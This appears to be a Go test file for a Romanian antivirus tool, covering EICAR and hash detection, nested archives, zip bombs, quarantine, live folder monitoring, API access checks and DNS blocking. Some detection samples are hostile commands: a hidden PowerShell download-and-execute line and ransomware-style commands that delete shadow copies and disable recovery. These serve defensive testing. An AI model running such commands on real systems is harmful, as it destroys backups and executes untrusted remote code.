package main

import (
	"archive/zip"
	"bytes"
	"crypto/sha256"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// Compus la rulare, ca sursa să nu fie ea însăși semnalată de antivirusuri.
var eicar = "X5O!P%@AP[4\\PZX54(P^)7CC)7}" + "$EICAR-STANDARD-" + "ANTIVIRUS-TEST-FILE!$H+H*"

func mk(t *testing.T) *App {
	a, err := newApp(t.TempDir())
	if err != nil || a.warn != "" {
		t.Fatal(err, a.warn)
	}
	return a
}
func put(t *testing.T, name string, b []byte) string {
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, b, 0o600); err != nil {
		t.Fatal(err)
	}
	return p
}
func zipOf(name string, b []byte) []byte {
	var w bytes.Buffer
	z := zip.NewWriter(&w)
	f, _ := z.Create(name)
	f.Write(b)
	z.Close()
	return w.Bytes()
}

func TestDetect(t *testing.T) {
	a := mk(t)
	bad := []byte("fisier marcat ca malware in test")
	s := sha256.Sum256(bad)
	big := make([]byte, 10<<20) // mai mare decât limita ținută în memorie
	s2 := sha256.Sum256(big)
	a.db.sha = buildSet(32, s[:], s2[:])
	pe := append([]byte("MZ"), make([]byte, 100)...)
	for _, c := range []struct {
		n     string
		b     []byte
		level int
	}{
		{"e.com", []byte(eicar), Confirmed},
		{"e.zip", zipOf("a/e.txt", []byte(eicar)), Confirmed},
		{"e2.zip", zipOf("b.zip", zipOf("e.txt", []byte(eicar))), Confirmed},
		{"m.bin", bad, Confirmed},
		{"m.zip", zipOf("m.bin", bad), Confirmed},
		{"mare.zip", zipOf("mare.bin", big), Confirmed},
		{"factura.pdf.exe", pe, Suspicious},
		{"poza\u202egpj.exe", pe, Suspicious},
		{"poza.jpg", pe, Suspicious},
		{"x.ps1", []byte("powershell -w hidden -nop IEX (New-Object Net.WebClient).DownloadString('http://x')"), Suspicious},
		{"x.bat", []byte("vssadmin delete shadows /all /quiet\nbcdedit /set recoveryenabled no"), Suspicious},
		{"nota.txt", []byte("Am citit despre EICAR si vssadmin delete shadows /all"), Clean},
		{"ok.ps1", []byte("Get-ChildItem | Sort-Object Length"), Clean},
		{"gol.txt", nil, Clean},
		{"stricat.zip", []byte("PK\x03\x04stricat"), Clean},
		{"poze.zip", zipOf("a.jpg", []byte("jpg")), Clean},
	} {
		r, err := a.eng.scanFile(put(t, c.n, c.b), false)
		if err != nil || r.Level != c.level {
			t.Errorf("%s: %+v %v", c.n, r, err)
		}
	}
}

func TestZipBomb(t *testing.T) {
	a := mk(t)
	var w bytes.Buffer
	z := zip.NewWriter(&w)
	for i := 0; i < 60; i++ {
		f, _ := z.Create(strings.Repeat("a", i+1))
		f.Write(make([]byte, 20<<20))
	}
	z.Close()
	r, err := a.eng.scanFile(put(t, "b.zip", w.Bytes()), false)
	if err != nil || !r.Limited {
		t.Fatal(r, err)
	}
}

func TestQuarantine(t *testing.T) {
	a := mk(t)
	p := put(t, "e.com", []byte(eicar))
	d := a.check(p, "", false, true)
	if d == nil || a.quarantine(d.ID) != nil {
		t.Fatal("carantină")
	}
	if _, err := os.Stat(p); err == nil {
		t.Fatal("originalul a rămas")
	}
	q := a.qlist()
	raw, _ := os.ReadFile(a.qpath(q[0].ID, ".q"))
	if bytes.Contains(raw, []byte("EICAR")) {
		t.Fatal("fișierul e încă activ")
	}
	os.WriteFile(p, []byte("altul"), 0o600)
	if a.restore(q[0].ID) == nil {
		t.Fatal("a suprascris un fișier existent")
	}
	os.Remove(p)
	if err := a.restore(q[0].ID); err != nil {
		t.Fatal(err)
	}
	b, _ := os.ReadFile(p)
	if string(b) != eicar || len(a.qlist()) != 0 || a.check(p, "", false, true) != nil {
		t.Fatal("restaurare")
	}
	// fișier schimbat între scanare și carantină
	p = put(t, "e2.com", []byte(eicar+" "))
	d = a.check(p, "", false, true)
	os.WriteFile(p, []byte("document important"), 0o600)
	if a.quarantine(d.ID) == nil {
		t.Fatal("a mutat un fișier schimbat")
	}
	if b, _ := os.ReadFile(p); string(b) != "document important" {
		t.Fatal("fișier pierdut")
	}
	if a.purge("../../x") == nil {
		t.Fatal("id invalid acceptat")
	}
}

func TestLiveAndCache(t *testing.T) {
	h := t.TempDir()
	t.Setenv("HOME", h)
	os.Mkdir(filepath.Join(h, "Downloads"), 0o700)
	a := mk(t)
	got := 0
	a.notify = func(Detection) { got++ }
	seen := map[string]stamp{}
	a.liveOnce(seen, true)
	p := filepath.Join(h, "Downloads", "nou.com")
	os.WriteFile(p, []byte(eicar), 0o600)
	a.liveOnce(seen, false)
	a.liveOnce(seen, false)
	a.liveOnce(seen, false)
	if got != 1 || len(a.qlist()) != 1 {
		t.Fatal(got, a.qlist())
	}
	// un fișier curat ținut minte este prins imediat ce apare în semnături
	b := []byte("curat azi")
	c := put(t, "c.bin", b)
	a.check(c, "", false, true)
	a.saveCache()
	a2, _ := newApp(a.dir)
	if len(a2.cache) != 1 {
		t.Fatal("memorie neîncărcată")
	}
	s := sha256.Sum256(b)
	a2.db.sha = buildSet(32, s[:])
	if a2.check(c, "", false, true) == nil {
		t.Fatal("ratat după actualizare")
	}
}

func TestWebSecurity(t *testing.T) {
	a := mk(t)
	h := a.handler("tok")
	do := func(host, tok string) int {
		r := httptest.NewRequest("GET", "/api/state", nil)
		r.Host = host
		r.Header.Set("X-Scut-Token", tok)
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		return w.Code
	}
	if do("127.0.0.1:1", "tok") != http.StatusOK || do("127.0.0.1:1", "x") != 403 || do("rau.com:1", "tok") != 403 {
		t.Fatal("acces")
	}
}

func TestDNS(t *testing.T) {
	d := &DNS{allow: map[string]struct{}{"bun.rau.com": {}}}
	m := parseHosts([]byte("# x\n0.0.0.0 rau.com\n127.0.0.1 localhost\n::1 ip6\nalt.ro\n"))
	d.block.Store(&m)
	for n, w := range map[string]bool{"rau.com": true, "a.rau.com": true, "bun.rau.com": false, "grau.com": false, "alt.ro": true, "com": false} {
		if d.listed(n) != w {
			t.Error(n)
		}
	}
	q := append([]byte{1, 2, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0}, "\x03rau\x03com\x00\x00\x01\x00\x01"...)
	r := d.handle(q, "udp")
	if len(r) != len(q)+16 || r[0] != 1 || !bytes.HasSuffix(r, []byte{0, 4, 0, 0, 0, 0}) {
		t.Fatal(r)
	}
	for i := range q {
		question(q[:i])
	}
}

func FuzzParsers(f *testing.F) {
	f.Add([]byte("MZ"))
	f.Fuzz(func(t *testing.T, b []byte) { parseAXML(b); question(b); peChecks(&Result{}, b, 0) })
}
